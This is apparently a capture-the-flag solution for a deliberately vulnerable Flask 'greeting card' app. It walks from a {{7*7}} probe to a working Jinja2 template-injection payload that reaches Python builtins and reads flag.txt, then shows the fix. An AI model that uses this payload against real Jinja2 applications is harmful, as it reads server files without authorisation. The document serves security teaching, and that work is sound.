# Solution: Greeting Card Co.

## Recon

The app has two routes:

- `GET /` — a static blurb pointing you at `/card?to=...` and listing
  `style=classic|birthday|thanks`.
- `GET /card?to=<name>&style=<style>` — renders a short card message with
  your name dropped in.

```
curl "http://127.0.0.1:5057/card?to=Alex"
-> A card for you, Alex! Wishing you all the best.
```

A quick sanity probe for template injection — send an arithmetic expression
instead of a name:

```
curl -G "http://127.0.0.1:5057/card" --data-urlencode "to={{7*7}}"
-> A card for you, 49! Wishing you all the best.
```

`{{7*7}}` came back evaluated as `49`, not printed literally. That means
whatever you put in `to` isn't just being inserted as *data* — it's being
parsed as Jinja2 *template syntax*. That's Server-Side Template Injection
(SSTI).

## Why

(Spoiler: this is literally in `app.py`, not hidden — but here's the
mechanism.) The server picks a template string for your chosen `style`,
does a plain Python `.replace("{name}", to)` on it, and *then* hands the
whole thing to `render_template_string()`. Your `to` value becomes part of
the template's source text before Jinja2 ever parses it — so any `{{ ... }}`
in it gets evaluated, not escaped.

## Exploiting it

Every Jinja2 template has an implicit `self` in scope (Jinja2's
`TemplateReference` to itself). Walking from there gets you to Python's
builtins, and from there to anything Python can do:

```
self.__init__.__globals__.__builtins__
```

From builtins, just call `open()` directly on the flag file — no need for
`os.popen()`/shelling out at all:

```
curl -G "http://127.0.0.1:5057/card" \
  --data-urlencode "to={{ self.__init__.__globals__.__builtins__.open('flag.txt').read() }}"
```

Verified output:

```
A card for you, FLAG{eab9e098d6d34fb2730a00a74c5023dd}
! Wishing you all the best.
```

(Your flag will differ — it's regenerated every time the app starts.)

## Why this works despite no file route existing

`flag.txt` was never reachable through Flask's routing at all — there's no
`/flag.txt` endpoint and nothing maps it as a static file (confirmed: a
direct `GET /flag.txt` 404s). The read didn't go through Flask's HTTP layer
or any file-serving code whatsoever. It went through Jinja2 → Python's
`open()` builtin, running with the same filesystem permissions as the Flask
process itself. This is the whole point of the lesson: **once you can get
arbitrary expressions evaluated in Jinja2's default (non-sandboxed)
environment, "no route serves that file" stops being a meaningful
boundary** — the attacker isn't using your routes at all anymore.

## The fix

Same fix as everywhere else in this repo: never build the template *source*
from user input.

```python
# Vulnerable (what app.py does):
template_source = CARD_TEMPLATES[style].replace("{name}", to)
return render_template_string(template_source)

# Fixed: pass `to` as context, let Jinja2's own {{ name }} substitution
# (which autoescapes) do the interpolation instead of string.replace().
CARD_TEMPLATES = {
    "classic": "A card for you, {{ name }}! Wishing you all the best.",
    ...
}
return render_template_string(CARD_TEMPLATES[style], name=to)
```
